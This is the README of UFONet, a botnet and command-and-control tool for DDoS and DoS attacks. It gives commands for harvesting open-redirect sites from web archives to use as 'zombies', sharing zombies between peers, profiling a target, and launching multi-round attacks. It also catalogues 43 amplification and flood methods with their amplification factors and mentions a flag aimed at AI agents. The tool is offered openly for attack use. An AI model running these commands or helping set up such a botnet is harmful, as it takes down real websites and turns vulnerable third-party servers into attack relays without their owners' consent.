=========================================================================== 

888     888 8888888888 .d88888b.  888b    888          888    
888     888 888        d88PY888b  8888b   888          888    
888     888 888       888     888 88888b  888          888    
888     888 8888888   888     888 888Y88b 888  .d88b.  888888 
888     888 888       888     888 888 Y88b888 d8P  Y8b 888    
888     888 888       888     888 888  Y88888 88888888 888    
Y88b. .d88P 888       Y88b. .d88P 888   Y8888 Y8b.     Y88b.  
 'Y88888P'  888        'Y88888P'  888    Y888  'Y8888   'Y8888

=========================================================================== 

Welcome to UFONet [ DDoS+DoS ] Botnet/C&C ;-)

===========================================================================

###############################
# Project info
###############################

- Website:  https://ufonet.03c8.net

###############################
# FAQ
###############################

   https://ufonet.03c8.net/FAQ.html

###############################
# Summary
###############################

UFONet - Is a set of hacktivist tools that allow launching coordinated 
         DDoS and DoS attacks and combine both in a single offensive.

###############################
# Installing
###############################

UFONet runs on many platforms:

You can try to automatically get all required libraries using (as root):

     python3 setup.py

For manual installation, run:

     sudo apt-get install -y --no-install-recommends python3-venv python3-dev libpython3.11-dev gcc libcurl4-openssl-dev libssl-dev
     python3 -m pip install --upgrade pip
     python3 -m pip install maxminddb requests urllib3 whois scapy pycryptodomex dnspython certifi pycurl

###############################
# Harvesting 'zombies'
###############################

UFONet recruits possible 'Open Redirect' vulnerable sites by harvesting the URLs a
domain has exposed over time from public web archives.

It keeps only those URLs whose query string carries a redirect parameter, like:

        '?redirect_uri='
        'check.cgi?url='
        'checklink?uri='
        'validator?uri='

To harvest a domain:

       ./ufonet --harvest 'site.com'

You can harvest several domains at once (space or comma separated):

       ./ufonet --harvest 'site.com, other.org'

At the end of the process, you will be asked if you want to check the list retrieved to see
if the urls are vulnerable.

       Do you want to check if the NEW possible zombies are valid? (Y/n)

If you accept, every candidate is validated and only the 'vulnerable' web apps are
appended to the file named: zombies.txt

  -------------
  Examples:

     + with verbose:       ./ufonet --harvest 'site.com' -v
     + with threads:       ./ufonet --harvest 'site.com' --threads 100

###############################
# Testing botnet
###############################

UFONet can test if your 'zombies' are vulnerable and can be used for attacking tasks. 

For example, open 'botnet/zombies.txt' (or another file) and create a list of possible 'zombies'. 
Remember that urls of the 'zombies' should be like this:

       http://target.com/check?uri=

After that, launch:

       ./ufonet -t 'botnet/zombies.txt'

You can test for XML-RPC Pingback vulnerability related 'zombies', with:

       ./ufonet --test-rpc

To check if your 'zombies' are still infected testing the whole botnet (this may take time!) try this:

       ./ufonet --test-all

And to check if your 'zombies' are still online run:

       ./ufonet --test-offline

Finally, you can order your 'zombies' to attack you and see how they reply to your needs using:

       ./ufonet --attack-me 

At the end of the process, you will be asked if you want to check the list retrieved to see 
if the urls are vulnerable.

       Do you want to check if the NEW possible zombies are valid? (Y/n)

After that, you will be asked to update the list adding automatically only the 'vulnerable' web apps.

       Do you want to update your army? (Y/n)

If your answer is 'Y', the file: "botnet/zombies.txt" will be updated.

  -------------
  Examples:

     + with verbose:        ./ufonet -t 'botnet/zombies.txt' -v
     + with proxy TOR:      ./ufonet -t 'botnet/zombies.txt' --proxy="http://127.0.0.1:8118"
     + with threads:        ./ufonet -t 'botnet/zombies.txt' --threads 50

     + test whole botnet:   ./ufonet --test-all
     + test XML-RPCs:       ./ufonet --test-rpc
     + search for offlines: ./ufonet --test-offline 
     + attack yourself:     ./ufonet --attack-me

###############################
# Sharing botnet
###############################

Several UFONet 'motherships' can share their validated 'zombies' with each other, peer-to-peer,
with no central server. Each exchange is signed (HMAC) with a shared key, so a 'mothership' only
ingests 'zombies' from peers that hold the same key.

Launch it with:

       ./ufonet --community --community-peers "https://node1/community,https://node2/community"

You can also do it from the SWARM tab in the Web GUI.

The shared key is read from the 'UFONET_COMMUNITY_KEY' environment variable, or from
'core/json/community.key' (auto-generated on first use). Share that key only with the
'motherships' you trust.

  -------------
  Examples:

     + with peers:        ./ufonet --community --community-peers "https://node1/community,https://node2/community"
     + with verbose:      ./ufonet --community --community-peers "https://node1/community" -v
     + with proxy TOR:    ./ufonet --community --community-peers "https://node1/community" --proxy="http://127.0.0.1:8118"

###############################
# Inspecting a target
###############################

UFONet can search for biggest file on your target by crawlering it:

       ./ufonet -i http://target.com

You can use this before to attack to be more effective.

       ./ufonet -a http://target.com -b "/biggest_file_on_target.xxx"

  -------------
  Example:

    +input:

       ./ufonet -i http://target.com

    +output:

       [...]

        +Image found: images/wizard.jpg
	(Size: 63798 Bytes)
	------------
	+Style (.css) found: fonts.css
	(Size: 20448 Bytes)
	------------
	+Webpage (.php) found: contact.php
	(Size: 2483 Bytes)
	------------
	+Webpage (.php) found: about.php
	(Size: 1945 Bytes)
	------------
	+Webpage (.php) found: license.php
	(Size: 1996 Bytes)
	------------
	================================================================================
	=Biggest File: http://target.com/images/wizard.jpg
	================================================================================
  -------------

###############################
# Abducting a target
###############################

UFONet can provide you some interesting information about your target:

       ./ufonet -x http://target.com

  -------------
  Example:

    +input:

       ./ufonet -x https://yahoo.com

    +output:

       [...]

       -Target URL: https://yahoo.com 
       -IP    : 206.190.39.42
       -IPv6  : OFF
       -Port  : 443
       -Domain: yahoo.com

       -Bytes in : 550.09 KB
       -Load time: 9.10 seconds

       -Banner: ATS
       -Vía   : http/1.1 usproxy3.fp.ne1.yahoo.com (ApacheTrafficServer), 
                http/1.1 media-router-fp25.prod.media.ir2.yahoo.com (ApacheTrafficServer [cMsSf ]) 

       -WAF/IDS: FIREWALL NOT PRESENT (or not discovered yet)! ;-)

       -Reports:

        + CVE-2017-7671 -> https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-7671
        + CVE-2017-5660 -> https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-5660
        
        [...]

        ---------
        [Info] Abduction finished... ;-)

   -------------

###############################
# Attacking a target
###############################

UFONet can attack your target in many different ways.

A target may include a port (e.g. http://target.com:8080).

For example, enter a target to attack with a number of rounds:

       ./ufonet -a http://target.com -r 10

On this example UFONet will attack the target a number of 10 times for each 'zombie'. That means that 
if you have a list of 1.000 'zombies' it will launch 1.000 'zombies' x 10 rounds = 10.000 requests to the target.

If you don't put any round it will apply only 1 by default.

Additionally, you can choose a place to recharge on target's site. For example, a large image, 
a big size file or a flash movie. In some scenarios where targets doesn't use cache systems 
this will make the attack more effective.

       ./ufonet -a http://target.com -b "/images/big_size_image.jpg"

  -------------
  Examples:

     + with verbose:     ./ufonet -a http://target.com -r 10 -v
     + with proxy TOR:   ./ufonet -a http://target.com -r 10 --proxy="http://127.0.0.1:8118"
     + with a place:     ./ufonet -a http://target.com -r 10 -b "/images/big_size_image.jpg"
     + with threads:     ./ufonet -a http://target.com -r 10 --threads 500

###############################
# Special attacks
###############################

UFONet uses different ways to exploit 'Open Redirect' vulnerabilities.

You can use UFONet to stress database on target by requesting random valid strings as search queries:

       ./ufonet -a http://target.com --db "search.php?q="

Also, it exploits (by default) XML-RPC Pingback Vulnerability, generating callback requests and increasing 
processing required by target.

You can test your list of 'XML-RPCs zombies' launching:

     ./ufonet --test-rpc

###############################
# Extra attacks
###############################

[DDoS] amplification / reflection:
 - FRAGGLE:    https://en.wikipedia.org/wiki/Fraggle_attack
 - TACHYON:    https://en.wikipedia.org/wiki/DNS_amplification_attack
 - MONLIST:    https://en.wikipedia.org/wiki/NTP_server_misuse_and_abuse
 - SMURF:      https://en.wikipedia.org/wiki/Smurf_attack
 - SNIPER:     https://en.wikipedia.org/wiki/Simple_Network_Management_Protocol
 - MEMCACHED:  https://en.wikipedia.org/wiki/Memcached
 - CHARGEN:    https://en.wikipedia.org/wiki/Character_Generator_Protocol
 - CLDAP:      https://en.wikipedia.org/wiki/Lightweight_Directory_Access_Protocol
 - SSDP:       https://en.wikipedia.org/wiki/Simple_Service_Discovery_Protocol
 - QOTD:       https://en.wikipedia.org/wiki/QOTD
 - TFTP:       https://en.wikipedia.org/wiki/Trivial_File_Transfer_Protocol
 - WSDISCO:    https://en.wikipedia.org/wiki/WS-Discovery
 - COAP:       https://en.wikipedia.org/wiki/Constrained_Application_Protocol
 - MSSQL:      https://en.wikipedia.org/wiki/Microsoft_SQL_Server
 - ARMS:       https://en.wikipedia.org/wiki/Apple_Remote_Desktop
 - PLEX:       https://en.wikipedia.org/wiki/Plex_(software)
 - NETBIOS:    https://en.wikipedia.org/wiki/NetBIOS
 - RIPV1:      https://en.wikipedia.org/wiki/Routing_Information_Protocol
 - SPRAY:      https://en.wikipedia.org/wiki/Denial-of-service_attack#Reflected_attack
 - MIDDLEBOX:  https://en.wikipedia.org/wiki/Network_middlebox
 - GETBULK:    https://en.wikipedia.org/wiki/Simple_Network_Management_Protocol

[DoS] direct floods:
 - LOIC:       https://en.wikipedia.org/wiki/Low_Orbit_Ion_Cannon
 - LORIS:      https://en.wikipedia.org/wiki/Slowloris_(software)
 - SLOWREAD:   https://en.wikipedia.org/wiki/Slowloris_(software)
 - GOLDENEYE:  https://en.wikipedia.org/wiki/Denial-of-service_attack#Application-layer_attacks
 - DBSTRESS:   https://en.wikipedia.org/wiki/Stress_testing_(software)
 - RAPIDRESET: https://en.wikipedia.org/wiki/HTTP/2
 - UFOSYN:     https://en.wikipedia.org/wiki/SYN_flood
 - XMAS:       https://en.wikipedia.org/wiki/Christmas_tree_packet
 - NUKE:       https://en.wikipedia.org/wiki/Sockstress
 - UFOACK:     https://en.wikipedia.org/wiki/Denial-of-service_attack
 - UFORST:     https://en.wikipedia.org/wiki/TCP_reset_attack
 - FINFLOOD:   https://en.wikipedia.org/wiki/Transmission_Control_Protocol#Connection_termination
 - DROPER:     https://en.wikipedia.org/wiki/IP_fragmentation_attack
 - OVERLAP:    https://en.wikipedia.org/wiki/IP_fragmentation_attack#Overlapping_fragment_attack
 - PINGER:     https://en.wikipedia.org/wiki/Ping_flood
 - UFOUDP:     https://en.wikipedia.org/wiki/UDP_flood_attack
 - SACKPANIC:  https://en.wikipedia.org/wiki/Transmission_Control_Protocol
 - RUDY:       https://en.wikipedia.org/wiki/R-U-Dead-Yet
 - PIPELINE:   https://en.wikipedia.org/wiki/HTTP_pipelining
 - TELNETIAC:  https://en.wikipedia.org/wiki/Telnet
 - ULTRAUDP:   https://en.wikipedia.org/wiki/UDP_flood_attack
 - DUKENUKE:   https://en.wikipedia.org/wiki/Sockstress

All ways could be combined, so UFONet can attack DDoS and DoS, at the same time.

###############################
# Updating
###############################

UFONet has implemented an option to update the tool to the latest stable version.

This feature can be used only if you have cloned it from a git respository.

To check your version you should launch:

       ./ufonet --update

This will update the tool automatically removing all files from old package.

###############################
# GUI/Web Interface
###############################

You can manage UFONet using a Web Interface. The tool has implemented a python web server 
connected to the core providing you a more user friendly experience.

To launch it use:

      ./ufonet --gui

This will open a tab on your default browser with the "Command Deck", a single-panel interface wired to the core:

 - BOTNET: world map plotting your "mothership" and the army locations
 - ATTACK: launch any weapon of the arsenal against a target (with a pre-flight check)
 - EXPLORE: research + inspect a target, and harvest new "zombies" from web archives
 - MOTHERSHIP STATS: live statistics and arsenal status of your "spaceship"
 - COMMS: an interactive shell to drive the core by command

###############################
# Timelog
###############################

--------------------------
11.12.2026 : v.2.3 (St4RSh1p F3d3R4t10n!)
--------------------------
 + Community: share validated 'zombies' peer-to-peer between motherships (--community) + SWARM GUI tab
 + Harvest now also recruits 'aliens' (POST form-handlers) into the botnet
 + Extra Attacks now honor the global request options (proxy, user-agent, X-Forwarded-For, timeout...)
 + GUI botnet map auto-refreshes after the GeoIP download (no restart needed)

--------------------------
04.12.2026 : v.2.2 (Ali3n AC4d3My B0Tn€T!)
--------------------------
 + GUI redesigned: "Alien Academy" interface
 + Arsenal: 3 new Extra Attacks -> DUKENUKE, TELNETIAC, ULTRAUDP (43 total)
 + Web GUI security hardening (CSRF, command injection, path traversal, XSS)

--------------------------
30.11.2026 : v.2.1 (W4Rr00M!)
--------------------------
 + GUI fully redesigned: single-panel "Command Deck"
 + Arsenal: 4 new Extra Attacks -> SACKPANIC, GETBULK, RUDY, PIPELINE (40 total)
 + GeoIP moved to keyless .mmdb data (DB-IP Lite, Creative Commons, self-hosted)
 + Installer now builds an isolated virtualenv (no system-wide --break-system-packages)
 + Operator public-IP check hardened: OpenDNS -> Cloudflare -> Google DNS before any HTTP service
 + Code: CLI/config split into config.py + settings.py
 + Zombie 'harvesting' from web archives ('--harvest')
 + Targets may now include a port (e.g. http://host:8080/)
 + New '--rps' flag: cap requests-per-second on each round
 + New '--ai-agent' flag: prints capability context for AI agents

--------------------------
20.05.2026 : v.2.0 (R3DST4R!)
--------------------------
 + 18 new Extra Attacks:
   - UDP amplification: MEMCACHED (UDP/11211, ~51000x), CHARGEN (UDP/19, ~358x),
     CLDAP (UDP/389, ~56x), SSDP (UDP/1900, ~30x), QOTD (UDP/17, ~140x),
     TFTP (UDP/69, ~60x), WSDISCO (UDP/3702, ~10x), COAP (UDP/5683, ~30x),
     MSSQL (UDP/1434, ~25x), ARMS (UDP/3283, ~36x), PLEX (UDP/32414, ~5x),
     NETBIOS (UDP/137, ~3.8x), RIPV1 (UDP/520, ~131x)
   - Modern TCP/HTTP: RAPIDRESET (HTTP/2 CVE-2023-44487),
     MIDDLEBOX (TCP CVE-2022, amp >65000x), SLOWREAD, GOLDENEYE, FINFLOOD
 + Extra Attacks now run STANDALONE (no zombies needed) via -m TARGET,
   and can be concatenated (ex: -m 'host' --ssdp 50 --loic 50)
 + 'Extra Attack(s)' help section reordered: DDoS first, DoS second
 + Auto-install of missing Python libs on first run
 + Pure-Python public IP detection (OpenDNS DNS reflection + HTTPS fallback)
 + Pool of 62 public DNS resolvers used at random (ninja mode)
 + 7 search engines (Bing, DuckDuckGo, Brave, Mojeek, Yahoo, Startpage, Ecosia)
 + 464 CWE-601 dorks (up from 294)
 + CDN/WAF detection (Cloudflare/Akamai/CloudFront/Fastly/Sucuri/Imperva/...)
 + argparse migration (was optparse); '--test-ufonet' runs the test suite
 + Banner refreshed with R3DST4R red-star insignia

--------------------------
25.08.2024 : v.1.9
--------------------------

--------------------------
02.03.2022 : v.1.8
--------------------------

--------------------------
14.07.2021 : v.1.7
--------------------------

--------------------------
17.08.2020 : v.1.6
--------------------------

--------------------------
08.06.2020 : v.1.5
--------------------------

--------------------------
01.02.2020 : v.1.4
--------------------------

--------------------------
10.03.2019 : v.1.3
--------------------------

--------------------------
03.02.2019 : v.1.2.1
--------------------------

--------------------------
31.12.2018 : v.1.2
--------------------------

--------------------------
26.09.2018 : v.1.1
--------------------------

--------------------------
08.03.2018 : v.1.0
--------------------------

--------------------------
14.07.2017 : v.0.9
--------------------------

--------------------------
21.10.2016 : v.0.8
--------------------------

--------------------------
17.08.2016 : v.0.7
--------------------------

--------------------------
05.11.2015 : v.0.6
--------------------------

--------------------------
24.05.2015 : v.0.5b
--------------------------

--------------------------
15.12.2014 : v.0.4b
--------------------------

--------------------------
27.09.2014 : v.0.3.1b
--------------------------

--------------------------
20.09.2014 : v.0.3b
--------------------------

--------------------------
22.06.2013 : v.0.2b
--------------------------

--------------------------
18.06.2013 : v.0.1b
--------------------------

###############################
# Thanks to
###############################

- BP<3
- UFo & Ikujam
- Phineas Fisher ;-)
- The Shadow Brokers (TSB) ;_)
- World Wide Antifas >-)
-------------------------

############
